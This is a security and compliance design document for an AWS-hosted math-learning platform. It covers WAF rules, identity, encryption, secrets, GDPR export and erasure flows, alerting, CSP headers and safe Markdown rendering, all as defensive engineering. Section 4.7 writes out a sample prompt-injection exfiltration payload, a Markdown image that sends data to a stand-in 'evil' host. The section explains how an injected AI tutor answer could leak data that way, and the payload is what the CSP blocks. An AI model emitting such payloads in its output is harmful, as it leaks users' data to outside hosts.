# 06 — Security & Compliance

> Scope: layered defence (edge to data), detective controls, the admin audit log, GDPR mechanics (consent, pseudonymization, DSAR export and erasure, retention, subprocessors, residency SCPs), incident response, SPA security headers and CSP, safe Markdown/LaTeX rendering, and supply chain controls.
> Prices are eu-north-1 / us-east-1 list prices as I understand them (late 2026) and are marked **(verify)** where I am not certain. Check them against the AWS pricing pages before you commit to a budget.

## 1. Summary

- **Add a 4th account, `security` (log archive and security tooling).** Accounts cost nothing. This account holds the org CloudTrail bucket and the immutable admin audit bucket, and is the delegated administrator for GuardDuty, Security Hub CSPM and IAM Access Analyzer. Prod operators therefore cannot delete the evidence of their own actions. The baseline's management, dev and prod accounts are unchanged.
- **The edge is the only public way in.** One shared CloudFront-scoped WAF web ACL `qmath-edge-acl-prod` covers the student, admin and API distributions, and a host-scoped rule enforces the admin IP allowlist. Shield Standard is automatic and free. API Gateway **HTTP APIs cannot take a WAF association**, so the API is served only through CloudFront. The CloudFront origin injects an `X-Origin-Verify` secret, a shared Lambda middleware rejects requests without it, and the JWT authorizer plus stage throttling still apply if someone bypasses CloudFront.
- **Identity:** the student pool uses Cognito Essentials with optional TOTP or passkey, refresh-token rotation and 30-day refresh validity. The admin pool uses Cognito **Plus**, which costs only cents at about 10 admins. It has no self sign-up, requires MFA (passkey or TOTP), enforces threat protection, exports auth events, sets 8 h refresh validity, and requires step-up re-authentication (`auth_time` < 10 min) for refunds, exports, erasure and flag changes. Admin tokens are accepted only by a separate admin HTTP API whose JWT authorizer trusts only the admin pool issuer.
- **Data protection:** use four customer-managed KMS keys per workload account (`pii`, `analytics`, `audit`, `secrets`), at about USD 4/month per account, for PII-bearing tables, buckets and secrets. Use AWS-owned keys for public course content and caches. S3 Bucket Keys are on everywhere. SCPs deny key disable and deletion except to the break-glass role.
- **Secrets:** Secrets Manager holds the Stripe restricted key, the Stripe webhook secret, the OAuth client secrets (Google, Microsoft, Apple .p8), the origin-verify secret and the iCal HMAC key, about 7 secrets at roughly USD 3/month per account. SSM SecureString (standard tier, free) holds only non-secret or low-sensitivity configuration. Lambdas read secrets through the Parameters and Secrets Lambda Extension with a 5-minute cache.
- **Cost-aware detective minimum at launch (about USD 45/month for prod, about USD 60/month all-in):** org CloudTrail (management events plus data events on two sensitive buckets only), GuardDuty foundational with S3 and Lambda protection in all accounts, IAM Access Analyzer external-access analysis (free), Security Hub CSPM with the AWS Foundational Security Best Practices standard **in prod only**, AWS Config with daily periodic recording in prod only, and Inspector Lambda standard scanning in prod. Defer these: Macie, Detective, Security Lake, CloudTrail Lake, GuardDuty Malware Protection for S3, Access Analyzer unused-access findings, and WAF Bot Control.
- **Admin audit log (FR-ADM-02, NFR-07):** admin API middleware writes each audit record synchronously with `PutObject` to `s3://qmath-admin-audit-<acct>` in the security account. The bucket uses Object Lock **compliance mode** with 2-year retention and SSE-KMS (`audit` key). Writes fail closed: if the write fails, the admin action fails. Records are queried with Athena (partition projection) behind an `auditor`-only admin route. Records contain only opaque IDs, never student names or emails, so the immutable store never conflicts with erasure.
- **GDPR:** consent is an append-only ledger with a cached snapshot that the analytics ingest checks on every batch. Analytics uses a random pseudonym (`pid`, UUIDv4) mapped to `sub` in one restricted table. DSAR export and erasure share one design: a Step Functions orchestrator, EventBridge fan-out to every module, and a DynamoDB completion tracker with a module registry, a 72 h timeout alarm and an erasure ledger that is replayed after any backup restore. Retention is set per data class (§5). An SCP plus an RCP enforce EU residency and explicitly deny the `global.*`/`us.*`/`apac.*` Bedrock inference profiles.
- **Frontend hardening:** CloudFront response headers policies set HSTS (preload), a strict CSP with Trusted Types and no `unsafe-eval`, `frame-ancestors 'none'`, COOP/CORP and a Permissions-Policy. CMS and AI-tutor Markdown is rendered with raw HTML disabled, KaTeX `trust:false` with size and expansion limits, rehype-sanitize and DOMPurify. Widgets are referenced by registry ID with schema-validated parameters and never as author-supplied script. CSP `img-src` also blocks prompt-injection exfiltration through Markdown images.
- **Supply chain:** CI uses GitHub OIDC to assume deploy roles (no long-lived keys). It runs gitleaks, Semgrep, `npm audit`/osv-scanner/pip-audit, and cdk-nag (`AwsSolutionsChecks`, errors fail synth) on every synthesized template. It also runs cfn-guard with a Qmath rule pack, cfn-policy-validator (Access Analyzer `validate-policy` and `check-no-new-access`) and an SBOM per build. Third-party GitHub Actions are pinned by SHA.

## 2. Components

| Component | AWS service | Key configuration | Module/owner | SRS IDs |
|---|---|---|---|---|
| Org guardrails | AWS Organizations SCPs + RCPs | OUs `Workloads/Prod`, `Workloads/Dev`, `Security`. SCPs: `scp-region-eu-only`, `scp-deny-bedrock-non-eu-profiles`, `scp-protect-security-baseline` (CloudTrail/GuardDuty/Config/Access Analyzer/SecurityHub stop or delete), `scp-protect-kms` (DisableKey, ScheduleKeyDeletion, PutKeyPolicy except deploy and break-glass roles), `scp-no-iam-users` (CreateUser/CreateAccessKey/CreateLoginProfile denied), `scp-deny-leave-org`, `scp-s3-bpa-locked`. RCP `rcp-data-perimeter`: S3/KMS/SecretsManager/SQS/STS reachable only by `aws:PrincipalOrgID` or `aws:PrincipalIsAWSService` | platform | PRV-07, C-08/09, NFR-06 |
| Root access | Organizations centralized root access management | Remove root credentials from dev, prod and security. Management account root keeps 2 FIDO2 keys in separate safes | platform | NFR-10 |
| Developer access | IAM Identity Center (home eu-north-1) | MFA always-on (FIDO2 preferred). Permission sets `ReadOnly`, `Developer` (dev full, prod read-only), `Operator-Prod` (time-boxed 4 h sessions), `SecurityAudit`. No IAM users | platform | NFR-10, NFR-07 |
| Break-glass | IAM user `breakglass` (mgmt) + role `BreakGlassAdmin` (each account) | Console password and hardware MFA sealed in a vault, no access keys. The role trusts only that user with `aws:MultiFactorAuthPresent`. EventBridge alarm on any use | platform | NFR-10 |
| Security account | AWS account `qmath-security` | Delegated admin for GuardDuty, Security Hub CSPM and Access Analyzer. Holds `qmath-org-cloudtrail-<id>` and `qmath-admin-audit-<env>` buckets and the Athena workgroup `qmath-audit` | security | NFR-07, NFR-09 |
| Edge WAF (prod) | AWS WAF (CLOUDFRONT scope, us-east-1) | `qmath-edge-acl-prod` on the `app`, `admin` and `api` distributions. Rules in order: (1) `AdminHostIpAllow`: Host=`admin.qmath.<tld>` or path `/admin-api/*` and source IP not in `qmath-admin-ipset` → BLOCK. (2) `AWSManagedRulesAmazonIpReputationList`. (3) `AWSManagedRulesCommonRuleSet` with `SizeRestrictions_BODY` set to COUNT and scoped back in except for `/api/cms/*` and `/api/webhooks/stripe`. (4) `AWSManagedRulesKnownBadInputsRuleSet`. (5) rate-based `GlobalPerIp` 1,000 req/5 min/IP. (6) rate-based `SensitivePerIp` 100 req/5 min on `/api/tutor/*`, `/api/auth/*`, `/api/privacy/*`. All rules start in COUNT for 14 days. Logging to S3 is filtered to BLOCK and COUNT only | security / networking | NFR-06, FR-ADM-01 |
| Edge WAF (dev) | AWS WAF | `qmath-edge-acl-dev`: one IP-set allow rule, default BLOCK, so dev SPAs and APIs are not public | security | NFR-11 |
| DDoS | Shield Standard | Automatic on CloudFront and Route 53, no cost. Shield Advanced (USD 3,000/month) is rejected | networking | NFR-06 |
| Security headers | CloudFront response headers policies | `qmath-student-headers` and `qmath-admin-headers` (§4.6). CSP starts in `Report-Only` and reports to `/api/csp-report` | frontend / security | NFR-06 |
| Origin verification | CloudFront custom origin header + Lambda middleware | Header `X-Origin-Verify: <secret>` from Secrets Manager `qmath/edge/origin-verify`. Rotated every 90 days with a dual-value accept window. The shared `@qmath/middleware` package rejects mismatches with 403. The `execute-api` default endpoint is disabled and the API uses a regional custom domain | networking / security | NFR-06 |
| Student identity | Cognito user pool `qmath-students` (Essentials) | Email verification, optional TOTP and passkey MFA, password policy (min length 12, no other complexity rules) with the compromised-password check where available (verify on Essentials), lockout after 5 failures (built-in). Refresh-token rotation on, refresh validity 30 d, access token 30 min. Pre-token-generation v2 adds the `pid` claim (no consent in the token) | identity | FR-AUTH-01..03 |
| Admin identity | Cognito user pool `qmath-admins` (Plus) | Admin-create-only, MFA REQUIRED (passkey or TOTP, no SMS), threat protection in full-function (enforce) mode, auth-event export to CloudWatch Logs `/qmath/cognito/admin-auth` (1 y). Groups `admin-support`, `admin-finance`, `content-author`, `content-reviewer`, `auditor`, `superuser`. Refresh 8 h, access 15 min | identity / admin | FR-ADM-01/02, NFR-07 |
| API authorization | API Gateway HTTP API JWT authorizers | `qmath-api` trusts the student issuer and audience. `qmath-admin-api` trusts the admin issuer only and requires per-route scopes and groups (`cognito:groups`) checked again in the handler. Stage default throttling 100 rps with burst 200 and per-route overrides (`/tutor/*` 20 rps) | each module | NFR-06 |
| Input validation | Lambda (zod for TS, Pydantic for Python) | Each handler validates the schema of body, path and query. `userId` always comes from the JWT `sub`, never from the request (IDOR prevention). Max body 256 KB except CMS (2 MB). Responses filtered through output DTOs | each module | NFR-06 |
| Workload IAM | IAM roles per Lambda + permissions boundary `qmath-workload-boundary` | One role per function, granted with CDK `grant*` on specific ARNs. The boundary denies `iam:*`, `organizations:*`, `kms:Decrypt` without `kms:ViaService`, and `s3:*` on `qmath-admin-audit*` except the audit writer. cdk-nag fails on wildcard resources unless the suppression is justified | platform | NFR-06 |
| Encryption keys | KMS CMKs | Per workload account: `alias/qmath-pii`, `alias/qmath-analytics`, `alias/qmath-audit` (security account), `alias/qmath-secrets`. Yearly automatic rotation, 30-day deletion window, key policies grant decrypt only to named module roles | security | NFR-06 |
| Secrets | Secrets Manager | Paths `qmath/billing/stripe-restricted-key`, `qmath/billing/stripe-webhook-secret`, `qmath/auth/google-client-secret`, `qmath/auth/microsoft-client-secret`, `qmath/auth/apple-signin-key`, `qmath/edge/origin-verify`, `qmath/planner/ical-hmac-key`. CMK `qmath-secrets`. Resource policy restricts reads to the owning role and the deploy role | module owners | NFR-06, PRV-06 |
| Audit trail (AWS API) | CloudTrail org trail `qmath-org-trail` | Home region eu-north-1, multi-region, log-file validation on, SSE-KMS, S3 in the security account with lifecycle to Glacier IR at 90 d and expiry at 400 d. Advanced selectors log data events **only** on `qmath-privacy-exports-*` and `qmath-admin-audit-*` | security | NFR-07, NFR-09 |
| Threat detection | GuardDuty (org, delegated admin = security) | Foundational sources plus S3 Protection plus Lambda Protection in every account and in us-east-1 (where the edge configuration lives). Malware Protection for S3, Runtime Monitoring, EKS and RDS stay off (not applicable). Findings go to EventBridge | security | NFR-09 |
| Posture | Security Hub CSPM + AWS Config | Prod and management accounts only. Standard: AWS Foundational Security Best Practices. Config records only the resource types FSBP uses, with daily periodic recording for high-churn types (Lambda, IAM role) | security | NFR-06, NFR-09 |
| Access analysis | IAM Access Analyzer | Organization external-access analyzer in the security account (free). Policy validation in CI. Unused-access analyzer deferred | security | NFR-06 |
| Vulnerabilities | Inspector (Lambda standard scanning) | Prod account only. Scans deployed functions and layers for CVEs published after deployment. Code scanning deferred (CI Semgrep covers it) | security | NFR-06 |
| Admin audit store | S3 Object Lock + Glue + Athena | `qmath-admin-audit-prod` (security account): versioning, Object Lock COMPLIANCE 730 d, SSE-KMS `qmath-audit`, a bucket policy that allows `PutObject` only from `qmath-admin-*` roles and denies `DeleteObject*` to all. Glue table `audit.admin_events` with partition projection on `dt`. Athena workgroup `qmath-audit` with an enforced 1 GB scan limit and encrypted results | admin / security | FR-ADM-02, NFR-07 |
| Consent ledger | DynamoDB `qmath-privacy-consent` | PK `USER#<sub>`, SK `CONSENT#<purpose>#<iso-ts>` (append-only) plus a snapshot item `SNAPSHOT`. CMK `pii`. PITR on | privacy (auth/profile) | PRV-01, FR-ANL-02 |
| Pseudonym map | DynamoDB `qmath-privacy-pseudonyms` | PK `sub` → `pid` (UUIDv4) plus GSI `pid`. Only the privacy, auth and export functions can read it | privacy | PRV-03 |
| DSAR / erasure tracker | DynamoDB `qmath-privacy-requests` + Step Functions Standard `qmath-dsar-export`, `qmath-erasure` | Request item with a `modules` map (`pending`, `done`, `failed`), `deadline` and `requestedBy`. 72 h module timeout, 30-day legal deadline alarm at day 20 | privacy | PRV-05, FR-ADM-04, FR-AUTH-04 |
| Erasure ledger | DynamoDB `qmath-privacy-erasure-ledger` | PK `pid`, `sub_hash` (SHA-256), `erasedAt`. No direct PII. Kept for 3 years. Replayed after any PITR or Backup restore | privacy | PRV-05, NFR-12 |
| Export bucket | S3 `qmath-privacy-exports-<env>` | SSE-KMS `pii`, Block Public Access, lifecycle expiry at 7 d, CloudTrail data events, downloads only by presigned URL (15 min) | privacy | PRV-05 |
| Security alerting | EventBridge rules + SNS `qmath-security-alerts` + Amazon Q Developer in chat applications (Slack) | Rules listed in §3 flow 9. SNS uses SSE-KMS and email subscriptions to `security@`. The Slack channel `#qmath-security` gets no student PII in payloads | security / ops | NFR-09 |
| Runbooks | Git repo `docs/runbooks/` + SSM Automation documents | Containment automations: `Qmath-DisableLambda` (reserved concurrency 0), `Qmath-RevokeCognitoUser`, `Qmath-RotateStripeKey`, `Qmath-BlockIp` (adds to WAF IP set) | security / ops | NFR-10 |
| CI security gates | GitHub Actions (or CodeBuild) | gitleaks, Semgrep, osv-scanner/`npm audit --audit-level=high`, pip-audit, cdk-nag, cfn-guard, cfn-policy-validator, syft SBOM, Dependabot/Renovate | platform | NFR-11 |

## 3. Connections & flows

1. **Browser → CloudFront (`app` / `admin` / `api`)**: HTTPS (TLS 1.2+, policy `TLSv1.2_2021`), synchronous. WAF evaluates each request at the edge and the response headers policy attaches security headers. No authentication at this layer apart from the admin IP allowlist.
2. **CloudFront → API Gateway HTTP API (regional custom domain, eu-north-1)**: HTTPS, synchronous. The origin header `X-Origin-Verify` is added. API GW runs the JWT authorizer (issuer, audience, `exp`, scopes), then the Lambda middleware checks the origin header, then validates the schema and authorizes the resource (`sub` ownership or admin group). `/api/*` behaviours use `CachingDisabled` and `AllViewerExceptHostHeader`, so no personalized data is cached at the edge.
3. **Admin SPA → Cognito admin pool managed login (`auth-admin.qmath.<tld>`)**: OAuth2 authorization code + PKCE with passkey or TOTP. Tokens are kept in memory only, with the refresh token in `sessionStorage`. For refund, export, erasure, flag-change or suspend actions, the handler checks `auth_time` ≤ 10 min. If the check fails it returns `401 step_up_required` and the SPA forces re-authentication with `prompt=login`.
4. **Admin Lambda → audit bucket (cross-account)**: S3 `PutObject` with `x-amz-checksum-sha256`, synchronous. **This write happens before the mutating action commits.** If it fails, the action is aborted and the API returns 503. Once the action finishes, a second record with the outcome (`result=success|failure`) is written. Auth is the `qmath-admin-*` role, allowed by the bucket policy and the KMS key policy on `qmath-audit`.
5. **Auditor → `GET /admin-api/audit?from&to&actor&targetId&action`**: admin API → `audit-query` Lambda (allowed only for the `auditor` and `superuser` groups) → Athena `StartQueryExecution` in workgroup `qmath-audit` through a cross-account role `qmath-audit-reader` in the security account → poll → paginated results. The query itself is audited as action `audit.query`.
6. **Consent capture**: the SPA banner (shown before any non-essential collection, with Swedish and English text versions) sends `PUT /api/privacy/consent {purposes:{analytics:bool, device_signals:bool, product_email:bool}, policyVersion, bannerHash, locale}` → privacy Lambda (JWT) → appends ledger items, overwrites `SNAPSHOT`, and emits `privacy.consent.changed`. Before sign-in, consent is kept only client-side in first-party `localStorage` and nothing non-essential is sent. It is synced to the ledger on first sign-in.
7. **Analytics ingest consent gate**: `POST /api/track` batch → ingest Lambda → `GetItem SNAPSHOT` (in-memory cache 60 s) → drops events for purposes that are not consented → replaces `sub` with `pid` (from the JWT claim) → Firehose. Withdrawal takes effect within 60 s server-side and immediately client-side.
8. **Data subject export (PRV-05, FR-ADM-04)**: `POST /api/privacy/exports` (student, fresh `auth_time`) or `POST /admin-api/privacy/{sub}/exports` (admin, step-up, audited) → privacy Lambda creates `REQ#<ulid>` in `qmath-privacy-requests` with `modules` copied from the SSM registry `/qmath/privacy/participants/*` → starts SFN `qmath-dsar-export` → `PutEvents privacy.export.requested {requestId, sub, pid, kind:"export"}` → each module's SQS-subscribed `privacy-handler` Lambda writes `exports/<requestId>/<module>.json` and emits `privacy.export.module_completed` → the tracker Lambda updates the map → SFN loops (Wait 15 min, then GetItem) until every module is `done`, or 72 h → zip Lambda builds `qmath-export-<requestId>.zip` (JSON plus a README in sv and en) → `privacy.export.completed` → notifications sends a "your export is ready" email with no data and no link. The student downloads in-app through `GET /api/privacy/exports/{id}`, which returns a 15-minute presigned URL. Objects expire after 7 days. Billing includes a Stripe customer, subscription and invoice summary fetched through the Stripe API. Analytics includes Athena results filtered on `pid`.
9. **Erasure (FR-AUTH-04, FR-ADM-04, PRV-05)**: request (student: password or passkey re-auth; admin: step-up plus reason) → privacy Lambda: `AdminDisableUser` + `AdminUserGlobalSignOut` **immediately**, and billing is asked to cancel the Stripe subscription at once → request status `scheduled`, `executeAt = now + 7 d` (grace period for undo, see the ADR) → an EventBridge Scheduler one-off starts SFN `qmath-erasure` → `privacy.erasure.requested {requestId, sub, pid, emailHash}` fan-out → per-module handlers (idempotent, keyed on `requestId`):
   - `tutor`: delete Q&A items by `sub`; anonymized aggregates stay.
   - `exams`: delete attempts and results.
   - `planner`: delete items, revoke the iCal token.
   - `gamification`: delete the city state.
   - `notifications`: delete in-app items, remove the address from the SES account suppression list, purge the email log.
   - `analytics`: delete `pid` rows with Athena `DELETE` (Iceberg, see §11), and raw S3 objects through the daily compaction job.
   - `billing`: Stripe `DELETE /v1/customers/{id}`. Invoice records required by Bokföringslagen are kept for 7 years in a minimized form (invoice ID, amount, date, country). Name and email are removed from Qmath copies.
   - `content`: no student data, so it reports `done` straight away.
   - `admin`: nothing to do. Audit records hold only opaque IDs and are kept under legitimate interest.

   Each handler emits `privacy.erasure.module_completed`. When every module is done, auth/profile deletes the profile row and the pseudonym map entry, then calls `AdminDeleteUser` (last step) → write erasure-ledger `{pid, sub_hash, erasedAt}` → `privacy.erasure.completed` → confirmation email to the address held encrypted on the request item, which is deleted from the item right after the send → audit record. On a timeout or DLQ message: `privacy.erasure.failed` → alarm → admin dashboard shows a "stuck requests" list and the operator redrives.
10. **Security alerting**: AWS service events (free on the default bus) in each account are forwarded to the security account's default bus → rules:
    - GuardDuty severity ≥ 7, plus any `AttackSequence:*` finding.
    - Security Hub CSPM findings with label CRITICAL or HIGH and `Workflow.Status=NEW`.
    - CloudTrail `ConsoleLogin` by root or `breakglass`.
    - `AssumeRole` into `BreakGlassAdmin`.
    - `iam:Put*Policy`, `Attach*`, `CreateRole` by any principal other than `cdk-*-cfn-exec-role*`.
    - KMS `DisableKey` or `ScheduleKeyDeletion`.
    - Organizations policy changes.
    - Access Analyzer active findings.
    - `qmath.admin` events with `action in (privacy.erasure.*, billing.refund > 1000 SEK, admin.user.create)`.

    Plus CloudWatch alarms for WAF `BlockedRequests` spikes, Cognito admin `SignInThrottles` or failed MFA, and an alarm when the Lambda `X-Origin-Verify` reject count is above 50/h. Targets: SNS → email and the Slack channel (Amazon Q Developer in chat applications). Payloads are summarized by an input transformer so that no IPs or user IDs go to Slack. Full details stay in the console.
11. **CI/CD → AWS**: GitHub Actions OIDC → `qmath-gha-deploy-<env>` role (trust is conditioned on `token.actions.githubusercontent.com:sub = repo:<org>/qmath:environment:<env>`) → `cdk deploy` through the CDK bootstrap roles. Prod needs the protected environment's manual approval (NFR-11). The security gates run before the synth artifact is promoted.
12. **Lambda → Secrets Manager**: the Parameters and Secrets Extension calls `localhost:2773` and caches for 300 s. The role's IAM policy allows `GetSecretValue` on one ARN only, and the key policy allows `kms:Decrypt` with `kms:ViaService=secretsmanager.eu-north-1.amazonaws.com`.

## 4. Security & IAM boundaries

### 4.1 Defense in depth, layer by layer
| Layer | Controls |
|---|---|
| Org/account | Separate dev, prod and security accounts. SCPs and an RCP (§4.4). Root removed from member accounts. Identity Center MFA. Break-glass only through a sealed user. |
| Edge | CloudFront with TLS 1.2+ only and HTTP→HTTPS redirect, WAF ACL (§2), Shield Standard, response headers policy, OAC for S3 origins (buckets are private with BPA on). Price class `PriceClass_100`. No Lambda@Edge, because it replicates code and logs outside the EU. CloudFront Functions only for SPA rewrites, and they never log request data. |
| Identity | Separate pools for students and admins. Admin is on Plus with enforced threat protection and mandatory MFA. Refresh-token rotation. Short access tokens. Social IdPs mapped to verified email only. Account linking is done explicitly by the pre-signup trigger, never automatically on an unverified email. |
| API | JWT authorizer on every route except `/webhooks/stripe` (Stripe signature check with `Stripe-Signature` and a 5-minute tolerance, plus Stripe source IP check in the handler), `/ical/{token}` (HMAC-SHA256 token, 128-bit, revocable, read-only, rate-limited by WAF) and `/csp-report` (WAF-limited, body ≤ 8 KB). Stage throttling, schema validation, CORS limited to the exact SPA origins with no credentials or wildcard. |
| Compute | One role per function, a permissions boundary, no secrets in environment variables, Powertools logger with key redaction (`email`, `name`, `token`, `answer`), Lambda functions outside VPCs (NFR-08: network segmentation by account and IAM, not a VPC; no NAT cost), reserved-concurrency caps on expensive functions (tutor, AI grading) as a denial-of-wallet control. |
| Data | DynamoDB and S3 SSE-KMS CMKs for PII. TLS enforced through bucket policies (`aws:SecureTransport=false` → Deny). DynamoDB PITR. AWS Backup vault `qmath-backup-prod` with a vault lock in governance mode, 35-day retention. |
| Logging | Org CloudTrail, CloudWatch Logs encrypted with the `pii` key, retention 30 d prod and 7 d dev, WAF logs (BLOCK and COUNT only) kept 30 d, admin audit log under Object Lock. |

### 4.2 Who can call what
- Student JWT → only `qmath-api` routes. Data is scoped to `sub` by the handlers, with DynamoDB keys built from `sub`.
- Admin JWT → only `qmath-admin-api`, which is reachable only from the allowlisted IPs. Route-to-group matrix:
  - `superuser`: all routes.
  - `admin-support`: account search, view, suspend, and export/erasure initiation. Two-person rule: erasure on behalf of a student also needs a second admin to approve within 24 h.
  - `admin-finance`: refunds, subscriptions.
  - `content-author`: CMS draft operations.
  - `content-reviewer`: review and publish. The API enforces `reviewer ≠ last author`.
  - `auditor`: audit queries, read-only.
- Developers → AWS through Identity Center. In prod: `ReadOnly` by default and `Operator-Prod` time-boxed, with a ticket ID required as the session tag (`aws:RequestTag/ticket`). No one other than the deploy role writes to prod data planes.
- Cross-module calls → none synchronous. Modules interact through EventBridge only, and each consumer's SQS queue policy allows only `events.amazonaws.com` with `aws:SourceArn` = its rule.

### 4.3 Encryption & keys (customer-managed vs AWS-owned, with cost)
| Data class | Key | Why | Cost |
|---|---|---|---|
| Profiles, consent, pseudonyms, privacy requests, tutor Q&A, exams, planner, billing tables, export bucket, CloudWatch Logs | CMK `qmath-pii` | Key policy restricts who can decrypt. CloudTrail records every decrypt, which serves as access evidence for DSAR and breach scoping | USD 1/month + USD 0.03 per 10k requests. DynamoDB caches data keys, so requests are low |
| Analytics S3 (raw and curated), Firehose, Athena results | CMK `qmath-analytics` | Product-owner analysts get decrypt on this key only, never on `pii` | USD 1 + low (Bucket Keys) |
| Admin audit, CloudTrail (security account) | CMK `qmath-audit` | Only the security account's auditor role can decrypt. Prod operators cannot read or alter it | USD 1 |
| Secrets Manager | CMK `qmath-secrets` | Lets us scope decrypt to each function's role | USD 1 |
| Public course content, SPA assets, gamification static data, feature flags | AWS-owned (SSE-S3 / DynamoDB default) | Not personal data. A CMK would only add cost and failure modes | USD 0 |

A **per-user crypto-shredding** key design was rejected: about 10k keys would cost USD 10k/month. Erasure relies on deletion plus 35-day backup expiry plus replaying the erasure ledger.

### 4.4 Secrets: Secrets Manager vs SSM SecureString
| | Secrets Manager | SSM Parameter Store SecureString (standard) |
|---|---|---|
| Cost | USD 0.40/secret/month + USD 0.05 per 10k calls | Free (standard tier) + KMS calls |
| Rotation | Managed rotation Lambda framework, staged versions (`AWSCURRENT`/`AWSPENDING`) for zero-downtime rotation | Manual |
| Resource policy | Yes (per-secret, cross-account possible) | No |
| CloudFormation dynamic reference into Cognito IdP config | `{{resolve:secretsmanager:...}}` supported | `ssm-secure` is supported only for some resource properties (verify for Cognito) |

**Decision:** Secrets Manager for the 7 real secrets (about USD 2.80/month per account). SSM standard parameters for non-secret configuration, the privacy module registry and public keys. Stripe: use a **restricted key** (`rk_live_…`) with only Customers, Checkout Sessions, Subscriptions, Refunds and Invoices (read) permissions. Rotate every 180 days and immediately on suspicion (runbook `Qmath-RotateStripeKey`). The webhook secret rotates together with the Stripe endpoint roll. OAuth client secrets are resolved at deploy time into the Cognito IdP configuration (Cognito keeps its own copy), so rotation means updating the secret and redeploying the identity stack.

### 4.5 SCPs for EU residency (PRV-07, C-08/09)
- `scp-region-eu-only` (attached to the Workloads and Security OUs): `Deny` `*` when `aws:RequestedRegion` is **not** in `[eu-north-1, eu-central-1, eu-west-1, eu-west-3, eu-south-1, eu-south-2, eu-central-2]`. The other EU regions exist only for Bedrock EU cross-region inference destinations, so a second statement denies everything except `bedrock:InvokeModel*`/`bedrock:Converse*`/`bedrock:ApplyGuardrail` in them. `NotAction` exemptions cover global and edge services: `iam:*`, `organizations:*`, `sts:*`, `route53:*`, `route53domains:*`, `cloudfront:*`, `wafv2:*` (CLOUDFRONT scope lives in us-east-1), `acm:*` (CloudFront certificates in us-east-1), `shield:*`, `budgets:*`, `ce:*`, `cur:*`, `health:*`, `support:*`, `trustedadvisor:*`, `account:*`, `chatbot:*`, `kms:*` and `cloudformation:*`/`s3:*`/`ssm:GetParameter*`, the last three only under a condition `ArnLike aws:PrincipalArn arn:aws:iam::*:role/cdk-*` for the us-east-1 CDK bootstrap and certificate stack. Exact list to be tested in dev first. A `BreakGlassAdmin` exemption is set with `ArnNotLike`.
- `scp-deny-bedrock-non-eu-profiles`: `Deny bedrock:InvokeModel*, bedrock:Converse*` on `arn:aws:bedrock:*:*:inference-profile/global.*`, `…/us.*`, `…/apac.*`, `…/us-gov.*`. This keeps a developer from switching to a cheaper global profile (PRV-07).
- `rcp-data-perimeter` (RCP): S3, KMS, Secrets Manager, SQS and STS deny access unless `aws:PrincipalOrgID = o-…` or `aws:PrincipalIsAWSService = true` (CloudFront OAC, CloudTrail, Firehose). This blocks exfiltration through a mis-set bucket policy.

### 4.6 CloudFront response headers policy & CSP
Common to both SPAs:
- `Strict-Transport-Security: max-age=63072000; includeSubDomains; preload`
- `X-Content-Type-Options: nosniff`
- `Referrer-Policy: strict-origin-when-cross-origin`
- `Cross-Origin-Opener-Policy: same-origin`
- `Cross-Origin-Resource-Policy: same-site`
- `X-Frame-Options: DENY`
- `Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=(), interest-cohort=()`

Network Information API and Battery API reads are not blocked by these directives, which fits PRV-02 signals that are collected only after consent.

Student CSP (`qmath-student-headers`):
```
default-src 'self';
script-src 'self';
style-src 'self'; style-src-attr 'unsafe-inline';      # KaTeX inline style attributes only
img-src 'self' data: https://assets.qmath.<tld>;
font-src 'self';
connect-src 'self' https://api.qmath.<tld> https://auth.qmath.<tld> https://cognito-idp.eu-north-1.amazonaws.com;
worker-src 'self' blob:;
frame-src 'none'; object-src 'none'; base-uri 'none'; form-action 'self' https://auth.qmath.<tld>;
frame-ancestors 'none'; upgrade-insecure-requests;
require-trusted-types-for 'script'; trusted-types qmath-sanitizer dompurify;
report-to csp; report-uri /api/csp-report
```
- No `unsafe-eval`. Use KaTeX rather than MathJax. Use a Plotly strict build or a three.js/D3-based renderer, and fail the CI build if a bundle needs `eval`/`new Function`. Bundle any `wasm` (for example a future Pyodide) and add `'wasm-unsafe-eval'` only if it is really needed.
- Stripe: use **hosted Checkout and the Customer Portal (redirects)**, so no Stripe JS or iframes are needed and the PCI scope stays SAQ-A (PRV-06).
- Admin CSP: the same, with `connect-src` limited to the admin API and the admin auth domain. Widget preview in the CMS (if arbitrary widgets are ever allowed) goes into a `sandbox="allow-scripts"` iframe on a separate origin `widgets.qmath-usercontent.<tld>`.
- Rollout: 14 days in `Content-Security-Policy-Report-Only`, then enforce. Reports go to `/api/csp-report` → Lambda → CloudWatch Logs with 14 d retention.

### 4.7 Safe Markdown / LaTeX / widgets (XSS in a CMS context)
- **Pipeline (shared package `@qmath/render`, also used to render AI tutor answers):** `remark-parse` → `remark-math` → `remark-rehype` with `allowDangerousHtml:false` → `rehype-katex` with `{trust:false, strict:'error', maxSize:20, maxExpand:500, throwOnError:false}` → `rehype-sanitize` (allowlist schema: no `style`, no `on*`, `href` only `https:` and relative, links get `rel="noopener noreferrer nofollow" target="_blank"`) → DOM insertion only through a Trusted Types policy that runs DOMPurify.
- **Write-time validation:** the CMS API Lambda runs the same pipeline on save and rejects raw HTML, `javascript:`/`data:` URLs, KaTeX `\href`, `\url`, `\htmlClass`, `\htmlData` and documents above 512 KB. Validation happens at write time, at publish time and again at render.
- **Widgets:** `:::widget{type="surface3d" params='{"fn":"sin(x)*cos(y)","range":[-3,3]}'}`. `type` must be in the bundled, code-reviewed widget registry. `params` are validated against that widget's JSON Schema. Math expressions are parsed by a restricted expression parser (an allowlist of functions and variables, no property access, no `import`, no `evaluate`) and are never `eval`'d.
- **Four-eyes publishing:** draft → review → published, and the reviewer must be a different admin from the last editor. This limits stored XSS by a single compromised author account. Admin-context XSS is the highest-impact case because the session is privileged, hence the strict admin CSP, in-memory tokens and step-up for sensitive actions.
- **AI output is untrusted:** the same sanitizer applies to tutor answers. CSP `img-src` and `connect-src` stop prompt-injection exfiltration through `![x](https://evil/?d=…)`, and links in tutor answers are shown with a visible domain.

## 5. Data stores & events

### Stores owned
| Store | Content | Retention |
|---|---|---|
| `qmath-privacy-consent` | Append-only consent records + snapshot | Account lifetime + 36 months as proof of consent. After erasure the records are re-keyed to `pid` only |
| `qmath-privacy-pseudonyms` | `sub`↔`pid` | Account lifetime. Deleted at erasure, which unlinks the analytics data |
| `qmath-privacy-requests` | DSAR/erasure tracker | 3 years (accountability). Email field deleted after the confirmation send |
| `qmath-privacy-erasure-ledger` | `pid`, `sub_hash`, `erasedAt` | 3 years (longer than any backup) |
| `qmath-privacy-exports-<env>` | Export zips | 7 days (lifecycle) |
